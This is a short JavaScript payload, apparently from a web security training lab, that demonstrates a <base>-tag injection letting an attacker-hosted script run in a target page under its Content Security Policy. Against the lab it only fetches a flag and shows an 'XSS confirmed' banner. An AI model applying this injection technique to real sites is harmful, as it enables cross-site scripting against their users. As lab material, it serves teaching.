// Served from the attacker origin (localhost:3001). If a <base> tag
// redirects the target page's relative script load here, this executes in
// the TARGET page's context (script src content always executes in the
// loading page's origin, regardless of which origin served the file).
// Calls the impact endpoint directly rather than depending on
// window.__labImpact, since load order relative to that helper isn't
// guaranteed here.
fetch('/api/labs/CSP5/impact', { method: 'POST' })
  .then(function (r) { return r.json(); })
  .then(function (data) {
    var el = document.createElement('div');
    el.style.cssText = 'position:fixed;top:0;left:0;right:0;background:#14532d;color:#d4f7dc;font-family:ui-monospace,monospace;padding:10px 16px;font-size:12px;z-index:9999;word-break:break-all;';
    el.textContent = 'XSS confirmed \u2014 flag: ' + data.flag + ' (copy this into the lab page)';
    document.body.insertBefore(el, document.body.firstChild);
  })
  .catch(function () {});
